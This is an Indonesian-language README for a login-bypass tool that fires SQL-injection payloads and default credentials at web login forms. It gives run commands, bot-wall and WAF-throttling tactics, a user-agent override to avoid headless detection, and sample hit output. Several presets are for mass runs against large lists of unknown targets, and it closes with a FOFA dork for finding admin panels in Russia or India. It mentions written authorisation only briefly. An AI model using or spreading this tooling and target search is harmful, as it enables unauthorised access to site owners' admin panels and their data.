# auth_bypass.py v4

Login bypass tester yang **hanya melaporkan temuan terbukti**.

Tool ini tidak menghasilkan status "mungkin" atau "suspect". Sebuah URL
masuk `result.txt` hanya kalau lolos **dua bukti sekaligus**:

1. **VERIFY** — path terlindungi terbuka tanpa form login, bukan halaman
   error (404/500/403), dan menampilkan penanda sesi positif
   (`logout` link atau ≥2 link menu admin).
2. **REPRODUCE** — cookie + localStorage + sessionStorage dibersihkan,
   payload dikirim ulang, berhasil lagi, lalu VERIFY diulang.

Yang tidak lolos dua bukti → `NO_BYPASS` (tidak ditulis ke `result.txt`).

---

## Fitur

- **Shape detection** — membedakan `user_pass`, `email_pass`, `phone_pass`,
  `password_only`, `passkey_only`, `phone_only`, `otp_only`, `user_only`,
  `not_login`, `no_field`. Form yang bukan login tidak diuji.
- **Negative control** — login pakai kredensial ngawur dulu; fingerprint
  halaman gagal direkam. Payload hanya diterima kalau hasilnya **berbeda**
  dari fingerprint gagal (path, visibility password, title, bucket panjang
  body). Pesan error yang berbeda tetap dianggap gagal.
- **Bot-wall handling** — interstitial LiteSpeed/openresty/Cloudflare
  ("One moment, please...", `wsidchk`, `wssplashchk`) ditunggu sampai
  selesai sebelum klasifikasi. UA di-override supaya tidak terbaca
  `HeadlessChrome`.
- **Error page detection** — status HTTP nyata dari performance entry +
  regex multibahasa (termasuk Indonesia: "tidak ditemukan") + 600 char
  pertama body.
- **WAF awareness** — deteksi Cloudflare / Sucuri / Imperva / Akamai di
  prescreen; backoff eksponensial (5s → 15s → 45s) saat `BLOCKED`;
  host-level cooldown (skip sisa URL di host yang sama setelah block).
- **Budget terbagi** — slot SQLi dan slot credential dipisah per shape,
  bukan konstanta global. Credential list mengikuti bentuk form.
- **Constraint validation dilonggarkan** — `form.noValidate`,
  `type=email/tel/url/number` → `text`, `pattern`/`required` dihapus,
  supaya payload SQLi benar-benar terkirim ke server.
- **Isolasi state** — `reset_browser()` penuh di loop SQLi,
  `reset_browser_light()` di loop credential (kurangi session churn).
- **Payload ringan dulu** — `admin'-- -`, `admin'#` sebelum
  `' OR 1=1 LIMIT 1 -- -+`. Kalau payload ringan sudah kena block,
  tidak buang budget ke payload berat.
- **Satu file output** — `result.txt` (human readable) dan `hits.tsv`
  (TSV) ditimpa tiap run. Pakai `AUTH_BYPASS_RUNDIR` untuk direktori
  berbeda per run.

---

## Instalasi

```bash
pip install selenium webdriver-manager termcolor requests beautifulsoup4
```

Chrome/Chromium harus tersedia. `chromedriver` di-resolve otomatis lewat
Selenium Manager atau `webdriver-manager`. Kalau gagal, set manual:

```bash
export CHROME_BINARY=/path/to/chrome
export CHROMEDRIVER=/path/to/chromedriver
```

---

## Usage

```bash
python auth_bypass.py -u <url>
python auth_bypass.py -l <file>

python auth_bypass.py -l list.txt --threads 2 --delay 6 --per-host 2 --max-attempts 12 --verbose
```

### Flag

| Flag | Default | Keterangan |
|---|---|---|
| `-u`, `--url` | — | Satu target |
| `-l`, `--list` | — | File daftar target (satu URL per baris, `#` untuk komentar) |
| `--dry-run` | off | Prescreen saja, tanpa browser |
| `-t`, `--threads` | 4 | Host paralel |
| `--delay` | 2.0 | Jeda dasar antar langkah (jitter 0.6×–1.4×) |
| `--max-attempts` | 10 | Total payload per target (SQLi + credential) |
| `--max-targets` | 0 | Batasi jumlah target (0 = semua) |
| `--per-host` | 3 | Maks URL per host |
| `--passkey` | off | Ikut uji gate passkey |
| `--verbose` | off | Progress + baris HIT di terminal |
| `--show` | off | Tampilkan jendela Chrome (grid otomatis) |
| `--insecure` | off | Abaikan cert invalid (lab/MITM sendiri) |
| `--binary` | `$CHROME_BINARY` | Path Chrome/Chromium |
| `--driver` | `$CHROMEDRIVER` | Path chromedriver |

### Budget per shape

Slot SQLi dan slot credential dipisah berdasarkan jumlah credential
aktual untuk shape tersebut (`sqli_slots = budget - len(cred_all)`).

| Shape | SQLi tersedia | Credential tersedia | `--max-attempts` untuk semua |
|---|---|---|---|
| `user_pass` | 10 | 8 | 18 |
| `email_pass` | 10 | 4 | 14 |
| `phone_pass` | 10 | 2 | 12 |
| `password_only` | 6 | 6 | 12 |
| `passkey_only` (+ `--passkey`) | 12 | 6 | 18 |

Dengan `--max-attempts 10` (default), misalnya untuk `user_pass`:
2 SQLi pertama + 8 credential. Naikkan budget kalau mau cakupan penuh.

---

## Mode run

### 1. Konservatif untuk WAF (massal)

Gunakan ini untuk daftar target besar yang belum dikenal. Thread rendah,
delay tinggi, satu URL per host.

```bash
python auth_bypass.py \
  -l targets.txt \
  --threads 1 \
  --delay 4 \
  --per-host 1 \
  --max-attempts 14 \
  --verbose
```

Kalau masih sering `BLOCKED`, turunkan lebih lanjut:

```bash
python auth_bypass.py \
  -l targets.txt \
  --threads 1 \
  --delay 6 \
  --per-host 1 \
  --max-attempts 12 \
  --verbose
```

Simpan hasil per batch tanpa saling menimpa:

```bash
AUTH_BYPASS_RUNDIR=./run_2026-01-15 \
python auth_bypass.py -l targets.txt --threads 1 --delay 4 --per-host 1 --max-attempts 14 --verbose
```

### 2. Massal standar (target sudah dikenal / lab)

```bash
python auth_bypass.py \
  -l targets.txt \
  --threads 4 \
  --delay 2.5 \
  --per-host 3 \
  --max-attempts 14 \
  --verbose
```

### 3. Single target dengan cakupan penuh

```bash
python auth_bypass.py \
  -u https://host/admin/login.php \
  --max-attempts 18 \
  --delay 3 \
  --verbose
```

Untuk `email_pass` (10 SQLi + 4 cred):

```bash
python auth_bypass.py -u https://host/admin/login.php --max-attempts 14 --delay 3 --verbose
```

Untuk `password_only` / `passkey_only` (6 SQLi + 6 cred):

```bash
python auth_bypass.py -u https://host/admin/login.php --max-attempts 12 --delay 3 --verbose
```

### 4. Dry run (prescreen saja)

Cek dulu bentuk form, bot-wall, captcha, dan WAF sebelum menjalankan
browser. Tidak mengirim kredensial.

```bash
python auth_bypass.py -l targets.txt --dry-run --verbose
```

### 5. Debug visual

Untuk target tunggal yang perlu dilihat langsung:

```bash
python auth_bypass.py -u https://host/admin/login.php --show --max-attempts 18 --verbose
```

Chrome muncul dalam grid. `--show` mengabaikan mode headless.

---

## Output

### `result.txt`

```
 Date: 2026-01-15 14:32:11
 Status: SQLI_BYPASS
 Target: https://host/admin/login.php
 Payload: ' OR 1=1 LIMIT 1 -- -+ | ' OR 1=1 LIMIT 1 -- -+
 Final URL: https://host/admin/dashboard.php
 Title: Admin Dashboard
 Bukti: marker autentikasi terlihat
=============================================
```

Status hanya dua: `SQLI_BYPASS` atau `CREDENTIAL_BYPASS`.

### `hits.tsv`

Satu baris per temuan, kolom dipisah tab:

```
timestamp  status  target  payload  final_url  title  bukti
```

Untuk diproses lanjut (grep, awk, import ke spreadsheet).

### Status akhir (di `--verbose`)

| Status | Arti |
|---|---|
| `CONFIRMED` | Lolos VERIFY + REPRODUCE |
| `NO_BYPASS` | Diuji, tidak ada temuan terbukti |
| `BLOCKED` | 403/429/503 atau marker WAF; host di-cooldown |
| `NO_FORM` | Tidak ada form login yang dikenali |
| `PASSKEY_GATE` | `passkey_only` tanpa `--passkey` |
| `OPEN_PANEL` | Panel tanpa form login (perlu cek manual) |
| `DEAD` | 404/410/5xx/SSL/ConnectionError |
| `ERROR` | Error lain |

---

## Catatan operasional

- **Scope** — tool ini hanya boleh dijalankan pada target yang ada dalam
  otorisasi tertulis. `--per-host 3` default adalah batas atas, bukan
  target.
- **Lockout** — 6–8 percobaan credential per target bisa memicu account
  lockout di aplikasi yang lock di 3–5 gagal. Untuk aplikasi seperti itu,
  kurangi `--max-attempts` atau skip target tersebut.
- **WAF** — backoff 5s → 15s → 45s berlaku per target yang kena block;
  host-level cooldown melewati sisa URL di host yang sama. Kalau host
  sering block, turunkan `--threads` dan naikkan `--delay`.
- **Rate limit** — `--delay` hanya jeda di dalam satu URL; antar worker
  paralel tidak ada sinkronisasi. Untuk massal konservatif pakai
  `--threads 1`.
- **Session churn** — `reset_browser_light()` di loop credential mengurangi
  jumlah sesi baru per host. Loop SQLi tetap `reset_browser()` penuh.
- **result.txt ditimpa** — tiap run men-truncate `result.txt` dan
  `hits.tsv`. Pakai `AUTH_BYPASS_RUNDIR` untuk menyimpan per run/batch.
- **Tidak ada evasion payload** — tool ini tidak melakukan obfuscation
  atau encoding payload. Fokus ke rate/throttle/backoff, bukan evasion.

---

## Verifikasi setelah update

```bash
python -m py_compile auth_bypass.py
python auth_bypass.py -l targets.txt --dry-run --verbose
python auth_bypass.py -u https://host/admin/login.php --max-attempts 18 --delay 3 --verbose
```

Cek pada run verbose:
- `shape=...` terdeteksi benar.
- Tidak ada status `VALIDATION_BLOCKED` (sudah dihapus).
- Total attempt di alasan `NO_BYPASS` sama dengan `--max-attempts`
  (atau jumlah payload tersedia untuk shape tersebut, mana yang lebih kecil).

## 15. Dork FOFA

is_domain="true" && (body="/admin" || body="/backend" || body="/manage" || body="/cp") && (title!="wordpress" || title!="joomla" || title!="cpanel") && (body!="wordpress" && body!="wp-content" && body!="wp-includes" && body!="wp-json" && body!="joomla" && body!="com_login" && body!="/administrator" && body!="cpanel" && body!="cpsess") && (country="RU" || country="IN")